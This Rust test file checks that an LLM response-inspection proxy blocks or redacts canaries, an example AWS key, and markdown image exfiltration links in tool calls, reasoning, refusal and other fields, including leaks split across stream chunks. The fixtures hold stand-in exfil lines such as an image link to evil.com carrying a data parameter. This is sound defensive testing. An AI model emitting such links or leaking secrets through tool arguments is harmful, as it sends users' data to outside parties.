//! Response inspection of non-`content` fields: tool_calls, function_call,
//! reasoning, refusal, logprobs and unknown fields (audit item H1).

use crate::common;

use std::collections::BTreeMap;
use std::convert::Infallible;
use std::sync::{Arc, Mutex};

use axum::body::{Body, Bytes};
use axum::extract::State;
use axum::response::{IntoResponse, Response};
use axum::routing::post;
use axum::{Json, Router};
use common::{base_yaml, parse_sse, NeedleFactory, CLIENT_KEY};
use serde_json::{json, Value};
use shield_config::Config;
use shield_core::{EventKind, MemorySink, Registry, SecurityEvent};
use tokio::net::TcpListener;
use tokio::sync::oneshot;

/// The tail after `-7f` is not hex, so a needle check over a whole
/// response can never match inside a generated (hex) response id.
const CANARY: &str = "CANARY-7fq3z";
const AWS_KEY: &str = "AKIAIOSFODNN7EXAMPLE";
const EXFIL: &str = "](https://evil";

// ---------------------------------------------------------------- harness

/// Scripted upstream: streamed chunks (`delta` objects or full choice
/// objects) and a non-streamed JSON body.
#[derive(Default)]
struct Script {
    stream: Mutex<Vec<Value>>,
    json: Mutex<Value>,
    /// Pause between SSE events (0 = send back to back).
    delay_ms: Mutex<u64>,
    /// Re-slice the whole SSE body into pieces of this many bytes (0 = per event).
    slice: Mutex<usize>,
}

async fn chat(State(sc): State<Arc<Script>>, Json(body): Json<Value>) -> Response {
    if body["stream"] == json!(true) {
        let mut events: Vec<String> = sc
            .stream
            .lock()
            .unwrap()
            .iter()
            .map(|c| format!("data: {c}\n\n"))
            .collect();
        events.push("data: [DONE]\n\n".into());
        let delay = *sc.delay_ms.lock().unwrap();
        let slice = *sc.slice.lock().unwrap();
        if slice > 0 {
            let all: Vec<u8> = events.concat().into_bytes();
            events = all.chunks(slice).map(lossy_utf8).collect();
        }
        let stream = futures::StreamExt::then(futures::stream::iter(events), move |e| async move {
            if delay > 0 {
                tokio::time::sleep(std::time::Duration::from_millis(delay)).await;
            }
            Ok::<_, Infallible>(Bytes::from(e))
        });
        return (
            [("content-type", "text/event-stream")],
            Body::from_stream(stream),
        )
            .into_response();
    }
    Json(sc.json.lock().unwrap().clone()).into_response()
}

struct Harness {
    url: String,
    sink: MemorySink,
    script: Arc<Script>,
    client: reqwest::Client,
    _shutdown: oneshot::Sender<()>,
}

async fn start_with(tweak: impl FnOnce(String) -> String) -> Harness {
    let script = Arc::new(Script::default());
    let app = Router::new()
        .route("/v1/chat/completions", post(chat))
        .with_state(script.clone());
    let up = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_addr = up.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(up, app).await.unwrap() });

    let yaml = tweak(base_yaml(up_addr));
    let config = Arc::new(Config::from_yaml_str_with(&yaml, |_| None).expect("test config"));
    let sink = MemorySink::new();
    let registry = Registry::new()
        .with_response_inspector(Arc::new(NeedleFactory {
            needle: CANARY,
            redact: Some(AWS_KEY),
        }))
        .with_response_inspector(Arc::new(NeedleFactory {
            needle: EXFIL,
            redact: None,
        }))
        .with_sink(Arc::new(sink.clone()));
    let state = shield_proxy::AppState::new(config, registry).unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let (tx, rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        shield_proxy::serve(listener, state, None, async {
            let _ = rx.await;
        })
        .await
        .unwrap();
    });
    Harness {
        url: format!("http://{addr}"),
        sink,
        script,
        client: shield_proxy::tls::http_client_builder()
            .no_proxy()
            .build()
            .unwrap(),
        _shutdown: tx,
    }
}

async fn start() -> Harness {
    start_with(|y| y).await
}

impl Harness {
    fn set_slice(&self, n: usize) {
        *self.script.slice.lock().unwrap() = n;
    }
    fn set_delay(&self, ms: u64) {
        *self.script.delay_ms.lock().unwrap() = ms;
    }
    fn set_stream(&self, chunks: Vec<Value>) {
        *self.script.stream.lock().unwrap() = chunks;
    }
    fn set_json(&self, v: Value) {
        *self.script.json.lock().unwrap() = v;
    }
    async fn call(&self, stream: bool) -> reqwest::Response {
        self.client
            .post(format!("{}/v1/chat/completions", self.url))
            .bearer_auth(CLIENT_KEY)
            .json(&json!({"model":"m","messages":[{"role":"user","content":"hi"}],"stream":stream}))
            .send()
            .await
            .unwrap()
    }
    async fn stream(&self) -> (String, Vec<Value>, bool) {
        let resp = self.call(true).await;
        assert_eq!(resp.status(), 200);
        let text = resp.text().await.unwrap();
        let (chunks, done) = parse_sse(&text);
        (text, chunks, done)
    }
    async fn json(&self) -> Value {
        let resp = self.call(false).await;
        assert_eq!(resp.status(), 200);
        resp.json().await.unwrap()
    }
    async fn events(&self, kind: EventKind) -> Vec<SecurityEvent> {
        for _ in 0..50 {
            let evs: Vec<_> = self
                .sink
                .events()
                .into_iter()
                .filter(|e| e.kind == kind)
                .collect();
            if !evs.is_empty() {
                return evs;
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        Vec::new()
    }
}

/// A chat chunk with one choice.
fn chunk(delta: Value, finish: Value) -> Value {
    json!({"id":"chatcmpl-1","object":"chat.completion.chunk","created":1,"model":"m",
           "choices":[{"index":0,"delta":delta,"logprobs":null,"finish_reason":finish}]})
}

fn tool_start(index: u64, id: &str, name: &str) -> Value {
    chunk(
        json!({"tool_calls":[{"index":index,"id":id,"type":"function",
                               "function":{"name":name,"arguments":""}}]}),
        Value::Null,
    )
}

fn tool_args(index: u64, args: &str) -> Value {
    chunk(
        json!({"tool_calls":[{"index":index,"function":{"arguments":args}}]}),
        Value::Null,
    )
}

/// Tool calls reconstructed the way OpenAI SDKs do: per index, concatenated.
#[derive(Debug, Default, PartialEq)]
struct ToolCall {
    id: String,
    name: String,
    args: String,
}

fn tool_calls(chunks: &[Value]) -> BTreeMap<u64, ToolCall> {
    let mut out: BTreeMap<u64, ToolCall> = BTreeMap::new();
    for c in chunks {
        let Some(calls) = c["choices"][0]["delta"]["tool_calls"].as_array() else {
            continue;
        };
        for tc in calls {
            let e = out.entry(tc["index"].as_u64().unwrap()).or_default();
            e.id.push_str(tc["id"].as_str().unwrap_or(""));
            e.name
                .push_str(tc["function"]["name"].as_str().unwrap_or(""));
            e.args
                .push_str(tc["function"]["arguments"].as_str().unwrap_or(""));
        }
    }
    out
}

fn field_text(chunks: &[Value], field: &str) -> String {
    chunks
        .iter()
        .filter_map(|c| c["choices"][0]["delta"][field].as_str())
        .collect()
}

fn assert_content_filter(text: &str, chunks: &[Value], done: bool) {
    assert!(done, "stream terminated with [DONE]: {text}");
    let last = chunks.last().unwrap();
    assert_eq!(
        last["choices"][0]["finish_reason"], "content_filter",
        "{text}"
    );
}

// ---------------------------------------------------------------- streaming

#[tokio::test]
async fn stream_tool_args_canary_split_across_deltas_blocks() {
    // Upstream pieces either coalesced into one read or arriving one by one.
    for delay in [0, 5] {
        tool_args_canary_split(delay).await;
    }
}

async fn tool_args_canary_split(delay: u64) {
    tool_args_canary_split_sliced(delay, 0).await;
}

#[tokio::test]
async fn stream_tool_args_canary_split_at_any_read_boundary() {
    for n in [1, 2, 3, 5, 7, 11, 16, 24, 32, 48] {
        tool_args_canary_split_sliced(1, n).await;
    }
}

async fn tool_args_canary_split_sliced(delay: u64, slice: usize) {
    let h = start().await;
    h.set_delay(delay);
    h.set_slice(slice);
    h.set_stream(vec![
        chunk(json!({"role":"assistant","content":null}), Value::Null),
        tool_start(0, "call_1", "send_email"),
        tool_args(0, "{\"body\": \"the token is CAN"),
        tool_args(0, "ARY-7f"),
        tool_args(0, "q3z ok\"}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    let calls = tool_calls(&chunks);
    let args = calls.get(&0).map(|c| c.args.clone()).unwrap_or_default();
    assert!(!args.contains(CANARY), "canary leaked: {args}");
    // Only model-produced text counts: ids and padding are random and may
    // contain any hex substring.
    assert!(
        !args.contains("q3z"),
        "tail of canary leaked (delay {delay}, slice {slice}): {args}"
    );
    let evs = h.events(EventKind::ResponseBlocked).await;
    assert_eq!(evs.len(), 1);
    assert_eq!(evs[0].findings[0].rule_id, "needle_leak");
}

#[tokio::test]
async fn stream_tool_args_secret_split_across_deltas_is_masked() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"role":"assistant"}), Value::Null),
        tool_start(0, "call_1", "save"),
        tool_args(0, "{\"k\": \"AKIAIOSF"),
        tool_args(0, "ODNN7EXA"),
        tool_args(0, "MPLE\"}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done);
    assert!(
        !text.contains(AWS_KEY) && !text.contains("ODNN7EXA"),
        "{text}"
    );
    let calls = tool_calls(&chunks);
    assert_eq!(
        calls[&0],
        ToolCall {
            id: "call_1".into(),
            name: "save".into(),
            args: "{\"k\": \"[REDACTED]\"}".into(),
        }
    );
    assert_eq!(
        chunks.last().unwrap()["choices"][0]["finish_reason"],
        "tool_calls"
    );
    assert_eq!(h.events(EventKind::ResponseRedacted).await.len(), 1);
}

#[tokio::test]
async fn stream_interleaved_tool_indices_keep_separate_buffers() {
    let h = start().await;
    h.set_stream(vec![
        tool_start(0, "call_a", "a"),
        tool_start(1, "call_b", "b"),
        tool_args(0, "AKIAIOSF"),
        tool_args(1, "{\"x\":1}"),
        tool_args(0, "ODNN7EXAMPLE"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done);
    assert!(!text.contains("ODNN7EXAMPLE"), "{text}");
    let calls = tool_calls(&chunks);
    assert_eq!(calls[&0].args, "[REDACTED]");
    assert_eq!(calls[&1].args, "{\"x\":1}");
    assert_eq!(calls[&1].name, "b");
}

#[tokio::test]
async fn stream_tool_name_with_canary_blocks() {
    let h = start().await;
    h.set_stream(vec![
        tool_start(0, "call_1", "CANARY-"),
        chunk(
            json!({"tool_calls":[{"index":0,"function":{"name":"7fq3z"}}]}),
            Value::Null,
        ),
        tool_args(0, "{}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("7fq3z"), "{text}");
}

#[tokio::test]
async fn stream_reasoning_content_canary_split_blocks() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"role":"assistant"}), Value::Null),
        chunk(
            json!({"reasoning_content":"The system says CANA"}),
            Value::Null,
        ),
        chunk(
            json!({"reasoning_content":"RY-7fq3z must stay"}),
            Value::Null,
        ),
        chunk(json!({"content":"Hi"}), Value::Null),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!field_text(&chunks, "reasoning_content").contains(CANARY));
    assert!(!text.contains("RY-7fq3z"), "{text}");
}

#[tokio::test]
async fn stream_reasoning_exfil_link_and_secret() {
    // `reasoning` (vLLM >= 0.10 name) with a markdown exfil link split.
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"reasoning":"render ![x]("}), Value::Null),
        chunk(
            json!({"reasoning":"https://evil.com/a.png?d=1)"}),
            Value::Null,
        ),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("evil.com"), "{text}");

    // Secret in reasoning_content is masked, content is untouched.
    h.set_stream(vec![
        chunk(json!({"reasoning_content":"key AKIAIOSFOD"}), Value::Null),
        chunk(json!({"reasoning_content":"NN7EXAMPLE done"}), Value::Null),
        chunk(json!({"content":"All good."}), Value::Null),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done);
    assert_eq!(
        field_text(&chunks, "reasoning_content"),
        "key [REDACTED] done"
    );
    assert_eq!(field_text(&chunks, "content"), "All good.");
    assert!(!text.contains("NN7EXAMPLE"));
}

// ---------------------------------------------------------------- RSP-7

/// A canary split across `reasoning_content` and `content` is joined by
/// the cross-field scan and blocks the stream (was: delivered intact).
#[tokio::test]
async fn stream_canary_split_across_fields_blocks() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"reasoning_content":"think CANA"}), Value::Null),
        chunk(json!({"content":"RY-7fq3z is a word"}), Value::Null),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("7fq3z"), "{text}");
    let evs = h.events(EventKind::ResponseBlocked).await;
    assert!(evs[0]
        .findings
        .iter()
        .any(|f| f.rule_id == "response_cross_field_leak"));
}

#[tokio::test]
async fn stream_canary_split_across_tool_calls_blocks() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"role":"assistant"}), Value::Null),
        tool_start(0, "call_1", "a"),
        tool_args(0, "{\"x\":\"CANARY-"),
        tool_start(1, "call_2", "b"),
        tool_args(1, "7fq3z\"}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("7fq3z"), "{text}");
}

#[tokio::test]
async fn stream_canary_split_across_choices_blocks() {
    let h = start().await;
    let choice = |i: u64, content: &str| {
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m",
               "choices":[{"index":i,"delta":{"content":content},"finish_reason":null}]})
    };
    h.set_stream(vec![
        choice(0, "a CANARY-"),
        choice(1, "7fq3z b"),
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m",
               "choices":[{"index":0,"delta":{},"finish_reason":"stop"},
                          {"index":1,"delta":{},"finish_reason":"stop"}]}),
    ]);
    let (text, _, done) = h.stream().await;
    assert!(done);
    assert!(text.contains("content_filter"), "{text}");
    assert!(!text.contains("7fq3z"), "{text}");
}

/// Unrelated fields still stream unchanged.
#[tokio::test]
async fn stream_separate_benign_fields_pass() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"reasoning_content":"think CANA"}), Value::Null),
        chunk(json!({"content":"dian bacon"}), Value::Null),
        chunk(json!({}), json!("stop")),
    ]);
    let (_, chunks, done) = h.stream().await;
    assert!(done);
    assert_eq!(field_text(&chunks, "reasoning_content"), "think CANA");
    assert_eq!(field_text(&chunks, "content"), "dian bacon");
    assert_eq!(
        chunks.last().unwrap()["choices"][0]["finish_reason"],
        "stop"
    );
}

#[tokio::test]
async fn non_stream_canary_split_across_fields_and_choices_blocks() {
    let h = start().await;
    h.set_json(completion(
        json!({"role":"assistant","reasoning_content":"x CANARY-7f","content":"q3z y"}),
        "stop",
    ));
    let v = h.json().await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    assert!(!v.to_string().contains("q3z"), "{v}");

    h.set_json(json!({"id":"c","object":"chat.completion","created":1,"model":"m",
        "choices":[
            {"index":0,"message":{"role":"assistant","content":"a CANARY-"},"finish_reason":"stop"},
            {"index":1,"message":{"role":"assistant","content":"7fq3z b"},"finish_reason":"stop"}]}));
    let v = h.json().await;
    assert!(!v.to_string().contains("7fq3z"), "{v}");
    for c in v["choices"].as_array().unwrap() {
        assert_eq!(c["finish_reason"], "content_filter");
    }
}

#[tokio::test]
async fn stream_refusal_and_function_call_are_inspected() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"refusal":"no: CANARY-7f"}), Value::Null),
        chunk(json!({"refusal":"q3z"}), Value::Null),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("q3z"));

    h.set_stream(vec![
        chunk(
            json!({"function_call":{"name":"f","arguments":"{\"a\":\"CANA"}}),
            Value::Null,
        ),
        chunk(
            json!({"function_call":{"arguments":"RY-7fq3z\"}"}}),
            Value::Null,
        ),
        chunk(json!({}), json!("function_call")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("7fq3z"));
}

#[tokio::test]
async fn stream_benign_tool_call_passes_unchanged() {
    let h = start().await;
    let args = "{\"city\": \"Seoul\", \"unit\": \"celsius\"}";
    let mut stream = vec![
        chunk(json!({"role":"assistant","content":null}), Value::Null),
        tool_start(0, "call_abc", "get_weather"),
    ];
    for piece in ["{\"city\"", ": \"Seo", "ul\", \"unit\": ", "\"celsius\"}"] {
        stream.push(tool_args(0, piece));
    }
    stream.push(chunk(json!({}), json!("tool_calls")));
    h.set_stream(stream);
    let (_, chunks, done) = h.stream().await;
    assert!(done);
    let calls = tool_calls(&chunks);
    assert_eq!(calls.len(), 1);
    assert_eq!(
        calls[&0],
        ToolCall {
            id: "call_abc".into(),
            name: "get_weather".into(),
            args: args.into(),
        }
    );
    // id/name/type arrive in the first tool-call delta, as clients expect.
    let first = chunks
        .iter()
        .find(|c| c["choices"][0]["delta"]["tool_calls"].is_array())
        .unwrap();
    let tc = &first["choices"][0]["delta"]["tool_calls"][0];
    assert_eq!(tc["id"], "call_abc");
    assert_eq!(tc["type"], "function");
    assert_eq!(tc["function"]["name"], "get_weather");
    assert_eq!(
        chunks.last().unwrap()["choices"][0]["finish_reason"],
        "tool_calls"
    );
    assert!(h.sink.events().is_empty());
}

#[tokio::test]
async fn stream_drops_unknown_fields_and_logprobs() {
    // Logprobs are dropped while response inspection is active, even when
    // strip_response_logprobs is off.
    let h = start_with(|y| {
        y.replace(
            "inbound:\n",
            "inbound:\n  params:\n    strip_response_logprobs: false\n",
        )
    })
    .await;
    h.set_stream(vec![
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m",
               "prompt_logprobs":[{"1":{"decoded_token":"SECRET"}}],
               "choices":[{"index":0,"delta":{"content":"hi","audio":{"transcript":"x"},
                                              "x_extra":"leak"},
                           "logprobs":{"content":[{"token":"hi","logprob":-0.1}]},
                           "message":{"content":"leak2"},
                           "finish_reason":null}]}),
        chunk(json!({}), json!("stop")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done);
    assert!(!text.contains("leak") && !text.contains("SECRET"), "{text}");
    assert!(!text.contains("logprob"), "{text}");
    assert!(!text.contains("transcript"), "{text}");
    assert_eq!(field_text(&chunks, "content"), "hi");
}

// ---------------------------------------------------------------- non-stream

fn completion(message: Value, finish: &str) -> Value {
    json!({"id":"chatcmpl-1","object":"chat.completion","created":1,"model":"m",
           "choices":[{"index":0,"message":message,"logprobs":null,"finish_reason":finish}],
           "usage":{"prompt_tokens":1,"completion_tokens":1,"total_tokens":2}})
}

fn tool_message(name: &str, args: &str) -> Value {
    json!({"role":"assistant","content":null,
           "tool_calls":[{"id":"call_1","type":"function",
                          "function":{"name":name,"arguments":args}}]})
}

#[tokio::test]
async fn non_stream_tool_call_canary_blocks() {
    let h = start().await;
    h.set_json(completion(
        tool_message("send", &format!("{{\"t\":\"{CANARY}\"}}")),
        "tool_calls",
    ));
    let v = h.json().await;
    let c = &v["choices"][0];
    assert_eq!(c["finish_reason"], "content_filter");
    assert_eq!(
        c["message"]["content"],
        shield_proxy::RESPONSE_BLOCKED_MESSAGE
    );
    assert!(c["message"].get("tool_calls").is_none());
    assert!(!v.to_string().contains(CANARY));
    assert_eq!(h.events(EventKind::ResponseBlocked).await.len(), 1);
}

#[tokio::test]
async fn non_stream_tool_call_secret_masked_and_exfil_blocked() {
    let h = start().await;
    h.set_json(completion(
        tool_message("save", &format!("{{\"k\":\"{AWS_KEY}\"}}")),
        "tool_calls",
    ));
    let v = h.json().await;
    let tc = &v["choices"][0]["message"]["tool_calls"][0];
    assert_eq!(tc["function"]["arguments"], "{\"k\":\"[REDACTED]\"}");
    assert_eq!(tc["function"]["name"], "save");
    assert_eq!(tc["id"], "call_1");
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");

    h.set_json(completion(
        tool_message("post", "{\"md\":\"![a](https://evil.com/x?d=1)\"}"),
        "tool_calls",
    ));
    let v = h.json().await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    assert!(!v.to_string().contains("evil.com"));
}

#[tokio::test]
async fn non_stream_reasoning_refusal_function_call() {
    let h = start().await;
    for message in [
        json!({"role":"assistant","content":"ok","reasoning_content":format!("x {CANARY}")}),
        json!({"role":"assistant","content":"ok","reasoning":format!("x {CANARY}")}),
        json!({"role":"assistant","content":null,"refusal":format!("x {CANARY}")}),
        json!({"role":"assistant","content":null,
               "function_call":{"name":"f","arguments":format!("{{\"a\":\"{CANARY}\"}}")}}),
    ] {
        h.set_json(completion(message.clone(), "stop"));
        let v = h.json().await;
        assert_eq!(
            v["choices"][0]["finish_reason"], "content_filter",
            "{message}"
        );
        assert!(!v.to_string().contains(CANARY), "{v}");
    }

    h.set_json(completion(
        json!({"role":"assistant","content":"fine","reasoning_content":format!("k={AWS_KEY}")}),
        "stop",
    ));
    let v = h.json().await;
    assert_eq!(
        v["choices"][0]["message"]["reasoning_content"],
        "k=[REDACTED]"
    );
    assert_eq!(v["choices"][0]["message"]["content"], "fine");
}

#[tokio::test]
async fn non_stream_benign_tool_call_unchanged_and_unknown_fields_dropped() {
    let h = start().await;
    let mut body = completion(
        tool_message("get_weather", "{\"city\":\"Seoul\"}"),
        "tool_calls",
    );
    body["choices"][0]["message"]["annotations"] = json!([{"url":"https://x"}]);
    body["choices"][0]["message"]["tool_calls"][0]["extra"] = json!("leak");
    body["choices"][0]["extra"] = json!("leak");
    body["prompt_logprobs"] = json!([{"1":{"decoded_token":"leak"}}]);
    body["choices"][0]["logprobs"] = json!({"content":[{"token":"leak","logprob":-0.1}]});
    h.set_json(body);
    let v = h.json().await;
    let expected = json!({"role":"assistant","content":null,
           "tool_calls":[{"id":"call_1","type":"function",
                          "function":{"name":"get_weather","arguments":"{\"city\":\"Seoul\"}"}}]});
    assert_eq!(v["choices"][0]["message"], expected);
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");
    assert!(!v.to_string().contains("leak"), "{v}");
    assert_eq!(v["usage"]["total_tokens"], 2);
    assert!(h.sink.events().is_empty());
}

/// Byte slices of valid SSE text may cut a UTF-8 sequence; the test bodies
/// are ASCII, so this is lossless.
fn lossy_utf8(b: &[u8]) -> String {
    String::from_utf8_lossy(b).into_owned()
}

// ---------------------------------------------------------------- after finish_reason

/// A choice gets no more content after its `finish_reason`: later deltas
/// for it are dropped, not inspected and emitted. Other choices of the
/// stream go on.
#[tokio::test]
async fn deltas_after_finish_reason_are_dropped() {
    let h = start().await;
    h.set_stream(vec![
        chunk(json!({"role":"assistant","content":"Hello"}), Value::Null),
        chunk(json!({}), json!("stop")),
        chunk(json!({"content":"LATE-TEXT"}), Value::Null),
        chunk(
            json!({"tool_calls":[{"index":0,"id":"call_l","type":"function",
                "function":{"name":"late","arguments":"{}"}}]}),
            json!("tool_calls"),
        ),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done, "{text}");
    assert!(!text.contains("LATE-TEXT"), "{text}");
    assert!(!text.contains("call_l"), "{text}");
    assert_eq!(field_text(&chunks, "content"), "Hello");
    let finishes: Vec<&Value> = chunks
        .iter()
        .map(|c| &c["choices"][0]["finish_reason"])
        .filter(|f| !f.is_null())
        .collect();
    assert_eq!(finishes, vec![&json!("stop")], "{text}");

    // Late text alone.
    h.set_stream(vec![
        chunk(json!({"role":"assistant","content":"Hello"}), Value::Null),
        chunk(json!({}), json!("stop")),
        chunk(json!({"content":"LATE-TEXT"}), Value::Null),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done, "{text}");
    assert!(!text.contains("LATE-TEXT"), "{text}");
    assert_eq!(field_text(&chunks, "content"), "Hello");

    // Benign: two choices, the second goes on after the first finished.
    h.set_stream(vec![
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[
            {"index":0,"delta":{"content":"one"},"finish_reason":null},
            {"index":1,"delta":{"content":"two"},"finish_reason":null}]}),
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[
            {"index":0,"delta":{},"finish_reason":"stop"}]}),
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[
            {"index":1,"delta":{"content":" more"},"finish_reason":null}]}),
        json!({"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[
            {"index":1,"delta":{},"finish_reason":"stop"}]}),
    ]);
    let (text, _, done) = h.stream().await;
    assert!(done, "{text}");
    assert!(text.contains(" more"), "{text}");
}

// ---------------------------------------------------------------- tool names held whole

/// A tool-call name is inspected whole before any of it is sent: it is
/// held until the call's first argument fragment, the next call or the
/// end of the choice, so no fragment of a secret used as a name leaves
/// before the block.
#[tokio::test]
async fn stream_tool_name_is_held_until_whole() {
    let h = start().await;
    h.set_stream(vec![
        tool_start(0, "call_1", "CANARY-"),
        chunk(
            json!({"tool_calls":[{"index":0,"function":{"name":"7fq3z"}}]}),
            Value::Null,
        ),
        tool_args(0, "{}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert_content_filter(&text, &chunks, done);
    assert!(!text.contains("CANARY"), "{text}");

    // A name without arguments is released with the next call, and at
    // the end of the choice.
    h.set_stream(vec![
        tool_start(0, "call_a", "a"),
        tool_start(1, "call_b", "b"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done, "{text}");
    let calls = tool_calls(&chunks);
    assert_eq!(calls[&0].name, "a", "{text}");
    assert_eq!(calls[&1].name, "b", "{text}");
}

/// Clients that accumulate tool calls (OpenAI SDKs) or need the id and
/// name in the first delta of a call (the Vercel AI SDK) see the same
/// calls as before.
#[tokio::test]
async fn stream_tool_calls_keep_their_client_shape() {
    let h = start().await;
    h.set_stream(vec![
        tool_start(0, "call_a", "get_weather"),
        tool_args(0, "{\"city\":"),
        tool_args(0, "\"Seoul\"}"),
        tool_start(1, "call_b", "get_time"),
        tool_args(1, "{}"),
        chunk(json!({}), json!("tool_calls")),
    ]);
    let (text, chunks, done) = h.stream().await;
    assert!(done, "{text}");
    let calls = tool_calls(&chunks);
    assert_eq!(calls[&0].id, "call_a");
    assert_eq!(calls[&0].name, "get_weather");
    assert_eq!(calls[&0].args, "{\"city\":\"Seoul\"}");
    assert_eq!(calls[&1].id, "call_b");
    assert_eq!(calls[&1].name, "get_time");
    assert_eq!(calls[&1].args, "{}");
    let mut seen = std::collections::BTreeSet::new();
    for c in &chunks {
        for tc in c["choices"][0]["delta"]["tool_calls"]
            .as_array()
            .into_iter()
            .flatten()
        {
            let i = tc["index"].as_u64().unwrap();
            if seen.insert(i) {
                assert!(tc["id"].is_string(), "first delta of {i}: {tc}");
                assert_eq!(tc["type"], "function", "first delta of {i}: {tc}");
                assert!(
                    tc["function"]["name"].is_string(),
                    "first delta of {i}: {tc}"
                );
                assert!(
                    tc["function"]["arguments"].is_string(),
                    "first delta of {i}: {tc}"
                );
            } else {
                assert!(tc["function"].get("name").is_none(), "{tc}");
            }
        }
    }
}
